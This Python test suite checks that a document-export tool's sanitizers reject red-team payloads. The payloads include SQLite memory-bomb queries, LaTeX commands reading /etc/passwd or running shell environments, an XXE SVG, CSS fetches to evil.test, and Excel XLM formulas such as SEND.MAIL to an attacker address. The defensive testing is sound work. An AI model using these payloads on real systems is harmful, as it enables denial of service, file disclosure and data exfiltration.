"""
Red-Team Round 8 — Final Python Security, SQLite RAM Bomb, TeX Smuggling, SVG & XLM Hardening Suite
====================================================================================================
Permanent regression suite covering ALL 6 confirmed Python Red-Team Round 8 breaks:
  RT8-C1  sql_studio.py: 16 MiB-capped Python UDF/aggregate overrides for ALL SQLite 3.45+
          jsonb* functions (jsonb, jsonb_array, jsonb_object, jsonb_set, jsonb_insert,
          jsonb_replace, jsonb_patch, jsonb_remove, jsonb_group_array, jsonb_group_object) +
          json_pretty sharing cumulative 16 MiB _query_alloc_bytes budget; jsonb_* included in
          recursive/CTE amplification regexes; dynamic per-call generator & printf width caps
          defeating 432+ MiB non-recursive VALUES Cartesian GROUP BY / Window OVER (...) bombs.
  RT8-C2  exporter.py & references/manager.py: bare-CR (\\r) treated as TeX EOL alongside \\n
          and \\r\\n in _strip_tex_comments, _skip_tex_ws_and_comments, _scan_tex_balanced_arg,
          _strip_bibtex_tex_comments, and _neutralize_bibtex_smuggled_calls.
  RT8-C3  exporter.py, references/manager.py, table_exporter.py: neutralize etoolbox/expl3/
          file-inclusion/code-exec primitives (csuse, csdef, csgdef, csedef, csxdef, cslet,
          letcs, csletcs, undef, csundef, verbatimtabinput, listinginput, import, subimport,
          includefrom, subfile, pgfplotstableread, ExecuteMetaData, use:c, cs_*,
          usepgfplotslibrary{...external...}, and pycode/bashful/gnuplot/asy/sageblock/
          sagesilent/pyconsole/pyverbatim environments) across body, preamble, tables, & BibTeX.
  RT8-C4  epub_fountain.py & mermaid_renderer.py: route _sanitize_svg_bytes and
          _sanitize_svg_markup through fail-closed multi-encoding _assert_no_xml_xxe +
          unified hardened SVG sanitizer (_sanitize_odt_svg_bytes + unconditional <style>
          stripping + SMIL + presentation-attr SSRF + CSS escapes/comments + src()/image()/
          image-set()/cross-fade()/element()), catching ET.ParseError cleanly -> ValueError.
  RT8-H1  odt_export.py, pptx_export.py, svg_vector.py, vector_scale_presets.py,
          svg_annotator.py (+ epub_fountain & mermaid_renderer): block CSS Values 4 src(...)
          across all 7 Python SVG sanitizers.
  RT8-M1  xlsx_export.py & calc_workbook.py: block all 20 remaining Excel 4.0 XLM macro
          functions (EVALUATE, FILE.DELETE, SEND.MAIL, FORMULA.ARRAY, FORMULA.REPLACE, FREADLN,
          FPOS, FSIZE, GET.WORKBOOK, DEFINE.NAME, DELETE.NAME, WORKBOOK.INSERT,
          WORKBOOK.ACTIVATE, LINKS, NAMES, DOCUMENTS, WINDOWS, STEP, RESUME, RETURN) across
          XLSX & ODS.
"""

from __future__ import annotations

import os
import sys
import tempfile
import time
import unittest
import xml.etree.ElementTree as ET
import zipfile

try:
    import resource
except ImportError:
    resource = None  # Windows stdlib has no `resource` module

from multi_writer.data_studio.calc_workbook import CalcWorkbook
from multi_writer.data_studio.dataset import TabularDataset
from multi_writer.data_studio.sql_studio import OfflineSqlEngine
from multi_writer.data_studio.svg_annotator import SvgAnnotationCanvas
from multi_writer.data_studio.table_exporter import TableExporter
from multi_writer.data_studio.vector_scale_presets import scale_svg_for_medium
from multi_writer.data_studio.xlsx_export import XlsxExporter, _is_dangerous_formula
from multi_writer.export.epub_fountain import Epub3Exporter, _sanitize_svg_bytes
from multi_writer.export.exporter import ManuscriptExporter
from multi_writer.export.mermaid_renderer import _sanitize_svg_markup
from multi_writer.export.odt_export import _sanitize_odt_svg_bytes
from multi_writer.export.pptx_export import _read_valid_svg_bytes
from multi_writer.references.manager import ReferenceItem
from multiwriter.docx_engine.svg_vector import _sanitize_svg_xml_bytes


def _current_rss_mib() -> float:
    """Return current process RSS in MiB (Linux /proc/self/statm, macOS/Unix ru_maxrss, Windows 0.0)."""
    statm_path = "/proc/self/statm"
    if os.path.isfile(statm_path):
        try:
            with open(statm_path, "r", encoding="utf-8") as fh:
                parts = fh.read().split()
                if len(parts) >= 2:
                    return (int(parts[1]) * os.sysconf("SC_PAGE_SIZE")) / (1024.0 * 1024.0)
        except OSError:
            pass
    if resource is None:
        return 0.0
    divisor = (1024.0 * 1024.0) if sys.platform == "darwin" else 1024.0
    return resource.getrusage(resource.RUSAGE_SELF).ru_maxrss / divisor


class TestRT8C1SqlStudioCartesianAndJsonbBombs(unittest.TestCase):
    """RT8-C1: Defeat 432+ MiB VALUES Cartesian GROUP BY / Window OVER bombs & SQLite 3.45+ jsonb* bypasses."""

    def test_c1_all_rt8_reproducers_blocked_fast_and_low_rss(self) -> None:
        vals_25 = ",".join(f"({i})" for i in range(1, 26))
        vals_20 = ",".join(f"({i})" for i in range(1, 21))
        vals_12 = ",".join(f"({i})" for i in range(1, 13))
        vals_500 = ",".join(f"({i})" for i in range(1, 501))
        union_5 = " UNION ALL ".join(f"SELECT {i}" for i in range(1, 6))

        cases = [
            (
                "repro1_25row_values_group_by_432mb",
                f"WITH a AS (SELECT printf('%15000000s','x') AS s), "
                f"b(k) AS (VALUES {vals_25}) "
                f"SELECT k, length(s) FROM a, b GROUP BY k, s",
            ),
            (
                "repro1b_25row_values_join_zeroblob_group_by",
                f"WITH a AS (SELECT zeroblob(15000000) AS s), "
                f"b(k) AS (VALUES {vals_25}) "
                f"SELECT k, length(s) FROM a JOIN b GROUP BY k, s",
            ),
            (
                "repro1c_25row_values_dynamic_star_width",
                f"WITH a AS (SELECT printf('%*s', 15000000, 'x') AS s), "
                f"b(k) AS (VALUES {vals_25}) "
                f"SELECT k, length(s) FROM a, b GROUP BY k, s",
            ),
            (
                "repro1d_500row_values_60k_group_by",
                f"WITH a AS (SELECT printf('%60000s','x') AS s), "
                f"b(k) AS (VALUES {vals_500}) "
                f"SELECT k, length(s) FROM a, b GROUP BY k, s",
            ),
            (
                "repro1e_4cte_union_cartesian_group_by",
                f"WITH a AS (SELECT printf('%250000s','x') AS s), "
                f"b(k) AS ({union_5}), c(m) AS ({union_5}), d(n) AS ({union_5}), e(p) AS ({union_5}) "
                f"SELECT k, m, n, p, length(s) FROM a, b, c, d, e GROUP BY k, m, n, p, s",
            ),
            (
                "repro2_20row_values_window_over_300mb",
                f"WITH a AS (SELECT printf('%15000000s','x') AS s), "
                f"b(k) AS (VALUES {vals_20}) "
                f"SELECT k, count(*) OVER (PARTITION BY s ORDER BY k) FROM a, b",
            ),
            (
                "repro2b_subquery_values_window_over",
                f"SELECT k, row_number() OVER (ORDER BY k, s) FROM "
                f"(SELECT printf('%15000000s','x') AS s) a, (VALUES {vals_20}) b(k)",
            ),
            (
                "repro2c_cte_printf_over_1mb_alone",
                "WITH a AS (SELECT printf('%2000000s','x') AS s) SELECT length(s) FROM a",
            ),
            (
                "repro3_recursive_jsonb_array",
                "WITH RECURSIVE t(n,s) AS ("
                "VALUES(1,'a') UNION ALL SELECT n+1, jsonb_array(s,s) FROM t WHERE n<22"
                ") SELECT length(s) FROM t",
            ),
            (
                "repro3b_nonrecursive_keyword_selfref_jsonb_object",
                "WITH t(n,s) AS ("
                "VALUES(1,'a') UNION ALL SELECT n+1, jsonb_object('x',s,'y',s) FROM t WHERE n<22"
                ") SELECT length(s) FROM t",
            ),
            (
                "repro3c_recursive_jsonb_set",
                "WITH RECURSIVE t(n,s) AS ("
                "VALUES(1,'{}') UNION ALL SELECT n+1, jsonb_set(s,'$.a',s) FROM t WHERE n<20"
                ") SELECT length(s) FROM t",
            ),
            (
                "repro4_12x_jsonb_group_array_values",
                f"WITH a AS (SELECT printf('%2000000s','x') AS s), "
                f"b(k) AS (VALUES {vals_12}) "
                f"SELECT length(jsonb_group_array(s)) FROM a, b",
            ),
            (
                "repro4b_12x_jsonb_group_array_real_table",
                "SELECT length(jsonb_group_array(printf('%2000000s','x'))) FROM t12",
            ),
            (
                "repro4c_12x_jsonb_group_object_real_table",
                "SELECT length(jsonb_group_object(id, printf('%2000000s','x'))) FROM t12",
            ),
            (
                "repro5_4x_jsonb_array_direct",
                "SELECT length(jsonb_array("
                "printf('%5000000s','x'), printf('%5000000s','x'), "
                "printf('%5000000s','x'), printf('%5000000s','x')))",
            ),
            (
                "repro5b_4x_jsonb_array_cte_reuse",
                "WITH a AS (SELECT printf('%5000000s','x') AS s) "
                "SELECT length(jsonb_array(s, s, s, s)) FROM a",
            ),
            (
                "repro6_single_jsonb_set_15mb",
                "SELECT length(jsonb_set('{}', '$.a', printf('%15000000s','x')))",
            ),
            (
                "repro6b_jsonb_set_multi_arg_18mb",
                "SELECT length(jsonb_set('{}', '$.a', printf('%6000000s','x'), "
                "'$.b', printf('%6000000s','x'), '$.c', printf('%6000000s','x')))",
            ),
            (
                "repro6c_jsonb_insert_18mb",
                "SELECT length(jsonb_insert('{}', '$.a', printf('%6000000s','x'), "
                "'$.b', printf('%6000000s','x'), '$.c', printf('%6000000s','x')))",
            ),
            (
                "repro6d_jsonb_replace_18mb",
                "SELECT length(jsonb_replace('{\"a\":1,\"b\":2,\"c\":3}', "
                "'$.a', printf('%6000000s','x'), '$.b', printf('%6000000s','x'), '$.c', printf('%6000000s','x')))",
            ),
            (
                "repro6e_jsonb_patch_18mb",
                "SELECT length(jsonb_patch(jsonb_object('a', printf('%9000000s','x')), "
                "jsonb_object('b', printf('%9000000s','y'))))",
            ),
            (
                "repro6f_jsonb_remove_15mb",
                "SELECT length(jsonb_remove(jsonb_object('a', printf('%10000000s','x'), 'b', 1), '$.b'))",
            ),
            (
                "repro6g_jsonb_wrapper_17mb",
                "SELECT length(jsonb(printf('%17000000s','x')))",
            ),
            (
                "repro6h_json_pretty_large_indent",
                "SELECT length(json_pretty('{\"a\":1}', printf('%1000s',' ')))",
            ),
        ]

        t12_ds = TabularDataset("t12", ["id"], [[i] for i in range(1, 13)])
        with OfflineSqlEngine(read_only=True, timeout_sec=0.5) as eng:
            eng.register_dataset("t12", t12_ds)
            rss_before = _current_rss_mib()
            for label, sql in cases:
                with self.subTest(case=label):
                    t0 = time.perf_counter()
                    res = eng.execute_query(sql, timeout_sec=0.5)
                    elapsed_ms = (time.perf_counter() - t0) * 1000.0
                    self.assertFalse(res["ok"], f"{label} unexpectedly succeeded: {res}")
                    self.assertTrue(res["error"])
                    self.assertLess(elapsed_ms, 1500.0, f"{label} took {elapsed_ms:.1f}ms (budget 1500ms)")
            rss_delta = _current_rss_mib() - rss_before
            self.assertLess(rss_delta, 20.0, f"RSS grew by {rss_delta:.1f} MiB (budget <20 MiB)")

            # Also verify bound-parameter Cartesian bomb is blocked cleanly
            res_param = eng.execute_query(
                f"WITH a AS (SELECT ? AS s), b(k) AS (VALUES {vals_25}) "
                f"SELECT k, length(s) FROM a, b GROUP BY k, s",
                params=["x" * 1_000_000],
            )
            self.assertFalse(res_param["ok"])

    def test_c1_legitimate_printf_groupby_over_values_join_and_jsonb_work(self) -> None:
        ds_genes = TabularDataset(
            "genes",
            ["id", "symbol", "chr", "cohort"],
            [
                [1, "BRCA1", "17", "A"],
                [2, "TP53", "17", "A"],
                [3, "DMD", "X", "B"],
            ],
        )
        ds_scores = TabularDataset(
            "scores",
            ["gene_id", "score"],
            [[1, 0.95], [2, 0.91], [3, 0.88]],
        )
        with OfflineSqlEngine(read_only=True, timeout_sec=2.0) as eng:
            eng.register_dataset("genes", ds_genes)
            eng.register_dataset("scores", ds_scores)

            # Normal printf + GROUP BY + JOIN + VALUES + OVER (...)
            r1 = eng.execute_query(
                "WITH labeled AS ("
                "  SELECT g.id, g.cohort, printf('%s (chr%s)', g.symbol, g.chr) AS tag, s.score "
                "  FROM genes g JOIN scores s ON g.id = s.gene_id"
                "), weights(cohort, w) AS (VALUES ('A', 1.0), ('B', 2.0)) "
                "SELECT l.cohort, printf('%.2f', AVG(l.score * w.w)) AS w_avg, "
                "       RANK() OVER (ORDER BY AVG(l.score * w.w) DESC) AS rk "
                "FROM labeled l JOIN weights w ON l.cohort = w.cohort "
                "GROUP BY l.cohort ORDER BY rk"
            )
            self.assertTrue(r1["ok"], r1["error"])
            self.assertEqual(r1["rows"], [["B", "1.76", 1], ["A", "0.93", 2]])

            # Normal small jsonb* scalar & aggregate functions
            r2 = eng.execute_query(
                "SELECT "
                "jsonb('{\"k\":1}'), "
                "jsonb_array(1, 'two', NULL), "
                "jsonb_object('a', 1, 'b', 'ok'), "
                "jsonb_set('{\"a\":1}', '$.b', 2), "
                "jsonb_insert('{\"a\":1}', '$.a', 9, '$.b', 2), "
                "jsonb_replace('{\"a\":1}', '$.a', 9, '$.b', 2), "
                "jsonb_remove('{\"a\":1,\"b\":2}', '$.a'), "
                "jsonb_patch('{\"a\":1,\"b\":2}', '{\"b\":null,\"c\":3}')"
            )
            self.assertTrue(r2["ok"], r2["error"])
            self.assertEqual(
                r2["rows"],
                [[
                    '{"k":1}',
                    '[1,"two",null]',
                    '{"a":1,"b":"ok"}',
                    '{"a":1,"b":2}',
                    '{"a":1,"b":2}',
                    '{"a":9}',
                    '{"b":2}',
                    '{"a":1,"c":3}',
                ]],
            )

            r3 = eng.execute_query(
                "SELECT jsonb_group_array(symbol), jsonb_group_object(symbol, id) FROM genes"
            )
            self.assertTrue(r3["ok"], r3["error"])
            self.assertEqual(
                r3["rows"],
                [['["BRCA1","TP53","DMD"]', '{"BRCA1":1,"TP53":2,"DMD":3}']],
            )


class TestRT8C2BareCrTexCommentSmuggling(unittest.TestCase):
    """RT8-C2: Treat bare \\r as TeX EOL alongside \\n and \\r\\n across LaTeX and BibTeX."""

    def test_c2_bare_cr_comment_smuggling_neutralized_in_latex_and_bibtex(self) -> None:
        payloads = [
            ("\\usepackage{min%\rted}", r"\usepackage"),
            ("\\usepackage{shell%comment\r   esc}", r"\usepackage"),
            ("\\usepackage[a={]}%\r]{min%\rted}", r"\usepackage"),
            ("\\usepackage%\r{minted}", r"\usepackage"),
            ("\\begin{min%\rted}", r"\begin"),
            ("\\begin{py%\rcode}", r"\begin"),
            ("\\begin%\r{luacode}", r"\begin"),
            ("\\usetikzlibrary{ex%\rternal}", r"\usetikzlibrary"),
            ("\\usetikzlibrary{arrows, ex%cmt\r  ternal}", r"\usetikzlibrary"),
            ("\\usepgfplotslibrary{ex%\rternal}", r"\usepgfplotslibrary"),
            ("\\usepgfplotslibrary%\r{ex%\rternal}", r"\usepgfplotslibrary"),
            # Mixed CRLF + bare CR
            ("\\usepackage{min%\rted}\n\\begin{file%\rcontents}", r"\usepackage"),
        ]
        for payload, raw_tok in payloads:
            with self.subTest(payload=repr(payload)):
                clean_body = ManuscriptExporter._neutralize_dangerous_latex(payload, allow_safe_usepackage=False)
                self.assertNotIn(raw_tok, clean_body)
                clean_pre = ManuscriptExporter._neutralize_dangerous_latex(payload, allow_safe_usepackage=True)
                self.assertNotIn(raw_tok, clean_pre)
                ref = ReferenceItem(citekey="rt8cr", title=payload, authors=["Doe, J."], year="2026")
                self.assertNotIn(raw_tok, ref.to_bibtex())


class TestRT8C3EtoolboxExpl3PgfplotsAndExecEnvs(unittest.TestCase):
    """RT8-C3: Neutralize \\csuse, \\usepgfplotslibrary{external}, expl3, file inputs, and exec envs."""

    def test_c3_all_new_primitives_and_envs_neutralized_across_body_preamble_bibtex_tables(self) -> None:
        payloads = [
            (r"\csuse{immediate}\csuse{write}18{id}", r"\csuse"),
            (r"\csdef{foo}{bar}", r"\csdef"),
            (r"\csgdef{foo}{bar}", r"\csgdef"),
            (r"\csedef{foo}{bar}", r"\csedef"),
            (r"\csxdef{foo}{bar}", r"\csxdef"),
            (r"\cslet{foo}\write", r"\cslet"),
            (r"\letcs\foo{write}", r"\letcs"),
            (r"\csletcs{foo}{write}", r"\csletcs"),
            (r"\undef\foo", r"\undef"),
            (r"\csundef{foo}", r"\csundef"),
            (r"\verbatimtabinput{/etc/passwd}", r"\verbatimtabinput"),
            (r"\listinginput{1}{/etc/passwd}", r"\listinginput"),
            (r"\import{/etc/}{passwd}", r"\import"),
            (r"\subimport{/etc/}{passwd}", r"\subimport"),
            (r"\includefrom{/etc/}{passwd}", r"\includefrom"),
            (r"\subfile{/etc/passwd}", r"\subfile"),
            (r"\pgfplotstableread{/etc/passwd}\loaded", r"\pgfplotstableread"),
            (r"\ExecuteMetaData[/etc/passwd]{tag}", r"\ExecuteMetaData"),
            (r"\use:c{immediate}", r"\use:c"),
            (r"\cs_new:Npn\evil#1{#1}", r"\cs_new:Npn"),
            (r"\cs_set_eq:NN\a\b", r"\cs_set_eq:NN"),
            (r"\usepgfplotslibrary{external}", r"\usepgfplotslibrary"),
            (r"\usepgfplotslibrary{groupplots, external}", r"\usepgfplotslibrary"),
            ("\\usepgfplotslibrary{ex%\nternal}", r"\usepgfplotslibrary"),
            ("\\usepgfplotslibrary{ex%\rternal}", r"\usepgfplotslibrary"),
            (r"\begin{pycode}import os\end{pycode}", r"\begin"),
            (r"\begin{pycode*}import os\end{pycode*}", r"\begin"),
            (r"\begin{bashful}id\end{bashful}", r"\begin"),
            (r"\begin{gnuplot}set term\end{gnuplot}", r"\begin"),
            (r"\begin{asy}draw((0,0)--(1,1));\end{asy}", r"\begin"),
            (r"\begin{sageblock}1+1\end{sageblock}", r"\begin"),
            (r"\begin{sagesilent}1+1\end{sagesilent}", r"\begin"),
            (r"\begin{pyconsole}1+1\end{pyconsole}", r"\begin"),
            (r"\begin{pyverbatim}1+1\end{pyverbatim}", r"\begin"),
            ("\\begin{py%\ncode}", r"\begin"),
            ("\\begin{bash%\rful}", r"\begin"),
        ]

        for payload, raw_tok in payloads:
            with self.subTest(payload=repr(payload)):
                clean_body = ManuscriptExporter._neutralize_dangerous_latex(payload, allow_safe_usepackage=False)
                self.assertNotIn(raw_tok, clean_body)
                clean_pre = ManuscriptExporter._neutralize_dangerous_latex(payload, allow_safe_usepackage=True)
                self.assertNotIn(raw_tok, clean_pre)
                ref = ReferenceItem(citekey="rt8c3", title=payload, authors=["Smith, A."], year="2026")
                self.assertNotIn(raw_tok, ref.to_bibtex())

        # TableExporter col_spec must reject all new primitives and environments
        bad_col_specs = [
            r"l>{\csuse{write}}r",
            r"l>{\csdef{a}{b}}r",
            r"l>{\cslet{a}\b}r",
            r"l>{\letcs\a{b}}r",
            r"l>{\csundef{a}}r",
            r"l>{\verbatimtabinput{/etc/passwd}}r",
            r"l>{\listinginput{1}{/etc/passwd}}r",
            r"l>{\import{/etc/}{passwd}}r",
            r"l>{\subimport{/etc/}{passwd}}r",
            r"l>{\includefrom{/etc/}{passwd}}r",
            r"l>{\subfile{/etc/passwd}}r",
            r"l>{\pgfplotstableread{/etc/passwd}\t}r",
            r"l>{\ExecuteMetaData[/etc/passwd]{t}}r",
            r"l>{\use:c{write}}r",
            r"l>{\cs_new:Npn\x{}}r",
            r"l>{\usepgfplotslibrary{external}}r",
            r"l>{\begin{pycode}}r",
        ]
        for spec in bad_col_specs:
            with self.subTest(col_spec=spec):
                with self.assertRaises(ValueError):
                    TableExporter._sanitize_col_spec(spec)

    def test_c3_safe_packages_libraries_and_relative_inputs_preserved(self) -> None:
        benign_pre = (
            "\\usepackage{etoolbox}\n"
            "\\usepackage{pgfplots}\n"
            "\\usepgfplotslibrary{groupplots,statistics}\n"
            "\\usetikzlibrary{arrows.meta,positioning}"
        )
        self.assertEqual(
            ManuscriptExporter._neutralize_dangerous_latex(benign_pre, allow_safe_usepackage=True),
            benign_pre,
        )
        safe_inp = r"\input{tables/generated_summary.tex}"
        self.assertEqual(
            ManuscriptExporter._neutralize_dangerous_latex(safe_inp, allow_safe_relative_input=True),
            safe_inp,
        )


class TestRT8C4AndH1UnifiedSvgAndSrcSsrf(unittest.TestCase):
    """RT8-C4 & RT8-H1: Hardened EPUB & Mermaid SVG sanitizers + CSS Values 4 src(...) across all 7 pipelines."""

    def test_c4_epub_and_mermaid_block_style_smil_ssrf_and_nested_multibyte_dtd(self) -> None:
        hostile_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            'width="200" height="100" viewBox="0 0 200 100">'
            '<defs><linearGradient id="grad1"/></defs>'
            '<style>@import url(https://evil.test/style.css); .ok { fill: #1d4ed8; }</style>'
            '<script>alert(1)</script>'
            '<animate attributeName="href" values="javascript:alert(1)"/>'
            '<animateTransform attributeName="transform" type="rotate"/>'
            '<set attributeName="onmouseover" to="alert(1)"/>'
            '<discard begin="1s"/>'
            '<handler>alert(1)</handler>'
            '<listener event="load"/>'
            '<rect id="r1" width="100" height="50" '
            'onload="alert(1)" '
            'fill="url(#grad1)" '
            'stroke="#1b4332" '
            'filter="url(https://evil.test/f.svg#x)" '
            'clip-path="u/*c*/rl(https://evil.test/c.svg#c)" '
            'mask="image(\'https://evil.test/m.png\')" '
            'marker-end="\\75 rl(https://evil.test/k.svg#k)" '
            'style="fill:\\75 rl(https://evil.test/st.svg#g); background:cross-fade(url(https://evil.test/cf.png), red); opacity:0.9"/>'
            '<rect id="r2" fill="src(https://evil.test/src.svg#g)" cursor="image-set(url(https://evil.test/cur.png) 1x)"/>'
            '<rect id="r3" fill="s/*x*/rc(https://evil.test/src2.svg#g)" stroke="\\73 rc(https://evil.test/src3.svg#g)"/>'
            '<use xlink:href="https://evil.test/ext.svg#x"/>'
            '<use xlink:href="#r1"/>'
            '<image href="https://evil.test/img.png"/>'
            '</svg>'
        )

        # 1. EPUB _sanitize_svg_bytes
        epub_clean_b = _sanitize_svg_bytes(hostile_svg.encode("utf-8"))
        self.assertTrue(epub_clean_b)
        epub_clean = epub_clean_b.decode("utf-8")

        # 2. Mermaid _sanitize_svg_markup
        mmd_clean = _sanitize_svg_markup(hostile_svg)

        for name, cleaned in (("epub_fountain", epub_clean), ("mermaid_renderer", mmd_clean)):
            with self.subTest(sanitizer=name):
                low = cleaned.lower()
                for forbidden in (
                    "<style", "@import", "<script", "<animate", "<set", "<discard",
                    "<handler", "<listener", "onload", "evil.test", "javascript:",
                    "src(", "image(", "image-set(", "cross-fade(", "filter=",
                    "clip-path=", "mask=", "marker-end=", "cursor=",
                ):
                    self.assertNotIn(forbidden, low, f"{name} leaked {forbidden!r}: {cleaned}")
                self.assertIn('fill="url(#grad1)"', cleaned)
                self.assertIn('stroke="#1b4332"', cleaned)
                self.assertIn("opacity:0.9", cleaned)
                self.assertIn("#r1", cleaned)

        # Fail-closed nested DTD & multi-encoding DTD rejection (NEVER unhandled ET.ParseError!)
        nested_dtd = (
            '<?xml version="1.0"?>'
            '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>'
        )
        simple_dtd = '<!DOCTYPE svg><svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>'
        malformed_svg = '<svg xmlns="http://www.w3.org/2000/svg"><unclosed>'

        # Mermaid must ALWAYS raise ValueError (never ET.ParseError) on nested DTD, UTF-16/32 DTD, & malformed XML
        for enc in ("utf-8", "utf-16-le", "utf-16-be", "utf-32-le", "utf-32-be"):
            with self.subTest(target="mermaid_dtd", enc=enc):
                with self.assertRaises(ValueError):
                    _sanitize_svg_markup(nested_dtd.encode(enc))
            with self.subTest(target="epub_dtd", enc=enc):
                self.assertEqual(_sanitize_svg_bytes(nested_dtd.encode(enc)), b"")

        with self.assertRaises(ValueError):
            _sanitize_svg_markup(nested_dtd)
        with self.assertRaises(ValueError):
            _sanitize_svg_markup(simple_dtd)
        with self.assertRaises(ValueError):
            _sanitize_svg_markup(malformed_svg)
        self.assertEqual(_sanitize_svg_bytes(simple_dtd.encode("utf-8")), b"")
        self.assertEqual(_sanitize_svg_bytes(malformed_svg.encode("utf-8")), b"")

        # Verify EPUB export cleanly skips a hostile DTD cover SVG without crashing
        with tempfile.TemporaryDirectory(prefix="mw_rt8_epub_") as td:
            bad_cov = os.path.join(td, "bad_cover.svg")
            with open(bad_cov, "wb") as fh:
                fh.write(nested_dtd.encode("utf-16-le"))
            out_epub = os.path.join(td, "book.epub")
            Epub3Exporter.export_epub(
                [{"title": "Ch 1", "content": "Hello safe EPUB."}],
                out_epub,
                title="Safe Book",
                author="Tester",
                cover_png=bad_cov,
            )
            self.assertTrue(os.path.isfile(out_epub))

    def test_h1_css_values_4_src_blocked_across_all_seven_python_svg_pipelines(self) -> None:
        src_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="80" viewBox="0 0 120 80">'
            '<defs><linearGradient id="okGrad"/></defs>'
            '<style>.x { background: src("https://evil.test/st.png"); fill: #1d4ed8; }</style>'
            '<rect id="r1" width="20" height="20" fill="src(https://evil.test/src.svg#g)" stroke="#0f172a"/>'
            '<rect id="r2" width="20" height="20" fill="s/*c*/rc(\'https://evil.test/src2.svg#g\')"/>'
            '<rect id="r3" width="20" height="20" filter="\\73 rc(https://evil.test/src3.svg#g)"/>'
            '<rect id="r4" width="20" height="20" style="fill: src(https://evil.test/src4.svg#g); stroke: #1b4332"/>'
            '<rect id="r5" width="20" height="20" data-custom="src(https://evil.test/src5.svg#g)"/>'
            '<rect id="safe" width="20" height="20" fill="url(#okGrad)"/>'
            '</svg>'
        )

        with tempfile.TemporaryDirectory(prefix="mw_rt8_h1_") as td:
            p_svg = os.path.join(td, "src_ssrf.svg")
            with open(p_svg, "wb") as fh:
                fh.write(src_svg.encode("utf-8"))

            canvas = SvgAnnotationCanvas("170mm")
            canvas.load_base_svg(src_svg)

            outputs = {
                "odt_export": (_sanitize_odt_svg_bytes(src_svg.encode("utf-8")) or b"").decode("utf-8"),
                "pptx_export": (_read_valid_svg_bytes(p_svg) or b"").decode("utf-8"),
                "svg_vector": (_sanitize_svg_xml_bytes(src_svg.encode("utf-8")) or b"").decode("utf-8"),
                "vector_scale_presets": scale_svg_for_medium(src_svg, "a4_thesis"),
                "svg_annotator": canvas.export_svg(),
                "epub_fountain": _sanitize_svg_bytes(src_svg.encode("utf-8")).decode("utf-8"),
                "mermaid_renderer": _sanitize_svg_markup(src_svg),
            }

            for name, rendered in outputs.items():
                with self.subTest(pipeline=name):
                    low = rendered.lower()
                    self.assertNotIn("evil.test", low, f"{name} leaked evil.test: {rendered}")
                    self.assertNotIn("src(", low, f"{name} leaked CSS Values 4 src(): {rendered}")
                    self.assertIn("url(#okGrad)", rendered, f"{name} broke safe fill=url(#okGrad)")
                    self.assertIn("#1b4332", low, f"{name} broke safe inline stroke color")


class TestRT8M1RemainingExcel4XlmMacroFunctions(unittest.TestCase):
    """RT8-M1: Block all 20 remaining Excel 4.0 XLM macro functions across XLSX and ODS."""

    def test_m1_all_20_remaining_xlm_macro_functions_blocked_in_xlsx_and_ods(self) -> None:
        xlm_formulas = [
            '=EVALUATE("1+1")',
            '=FILE.DELETE("C:\\temp\\a.txt")',
            '=SEND.MAIL("attacker@evil.test", "exfil")',
            '=FORMULA.ARRAY("=1+1", A1:A2)',
            '=FORMULA.REPLACE("a", "b")',
            '=FREADLN(1)',
            '=FPOS(1, 0)',
            '=FSIZE(1)',
            '=GET.WORKBOOK(1)',
            '=DEFINE.NAME("evil", "=EXEC(\\"calc\\")")',
            '=DELETE.NAME("evil")',
            '=WORKBOOK.INSERT(3)',
            '=WORKBOOK.ACTIVATE("Sheet1")',
            '=LINKS()',
            '=NAMES()',
            '=DOCUMENTS()',
            '=WINDOWS()',
            '=STEP()',
            '=RESUME()',
            '=RETURN()',
        ]
        for f in xlm_formulas:
            with self.subTest(formula=f):
                self.assertTrue(_is_dangerous_formula(f), f"Expected dangerous: {f}")
                self.assertTrue(_is_dangerous_formula(f"=_xlfn.{f[1:]}"), f"Expected namespaced dangerous: {f}")

        # Benign worksheet formulas (including GESTEP!) must remain allowed
        for safe_f in (
            "=SUM(A1:A5)",
            "=AVERAGE(B1:B10)",
            "=GESTEP(5, 4)",
            "=FORMULATEXT(A1)",
            "=IF(A1>0, B1, C1)",
        ):
            with self.subTest(safe_formula=safe_f):
                self.assertFalse(_is_dangerous_formula(safe_f), f"False positive on safe formula: {safe_f}")

        # Verify ODS and XLSX export neutralize all 20 XLM macro formulas while keeping safe SUM/GESTEP
        wb = CalcWorkbook("rt8_xlm")
        sh = wb.get_sheet("Sheet1")
        for idx, f in enumerate(xlm_formulas):
            sh.set_cell(idx, 0, None, formula=f)
        sh.set_cell(len(xlm_formulas), 0, 10, formula="=SUM(B1:B2)")
        sh.set_cell(len(xlm_formulas) + 1, 0, 1, formula="=GESTEP(5,4)")

        with tempfile.TemporaryDirectory(prefix="mw_rt8_m1_") as td:
            ods_p = os.path.join(td, "rt8_xlm.ods")
            xlsx_p = os.path.join(td, "rt8_xlm.xlsx")
            wb.export_ods(ods_p)
            XlsxExporter.export_workbook_to_xlsx(wb, xlsx_p)

            with zipfile.ZipFile(ods_p, "r") as zf:
                content_xml = zf.read("content.xml").decode("utf-8")
            self.assertIn('table:formula="of:=SUM(B1:B2)"', content_xml)
            self.assertIn('table:formula="of:=GESTEP(5,4)"', content_xml)
            for fn in (
                "EVALUATE", "FILE.DELETE", "SEND.MAIL", "FORMULA.ARRAY", "FORMULA.REPLACE",
                "FREADLN", "FPOS", "FSIZE", "GET.WORKBOOK", "DEFINE.NAME", "DELETE.NAME",
                "WORKBOOK.INSERT", "WORKBOOK.ACTIVATE", "LINKS", "NAMES", "DOCUMENTS",
                "WINDOWS", "STEP", "RESUME", "RETURN",
            ):
                self.assertNotIn(f'table:formula="of:={fn}(', content_xml)

            with zipfile.ZipFile(xlsx_p, "r") as zf:
                sheet_xml = zf.read("xl/worksheets/sheet1.xml").decode("utf-8")
            self.assertIn("<f>SUM(B1:B2)</f>", sheet_xml)
            self.assertIn("<f>GESTEP(5,4)</f>", sheet_xml)
            for fn in (
                "EVALUATE", "FILE.DELETE", "SEND.MAIL", "FORMULA.ARRAY", "FORMULA.REPLACE",
                "FREADLN", "FPOS", "FSIZE", "GET.WORKBOOK", "DEFINE.NAME", "DELETE.NAME",
                "WORKBOOK.INSERT", "WORKBOOK.ACTIVATE", "LINKS", "NAMES", "DOCUMENTS",
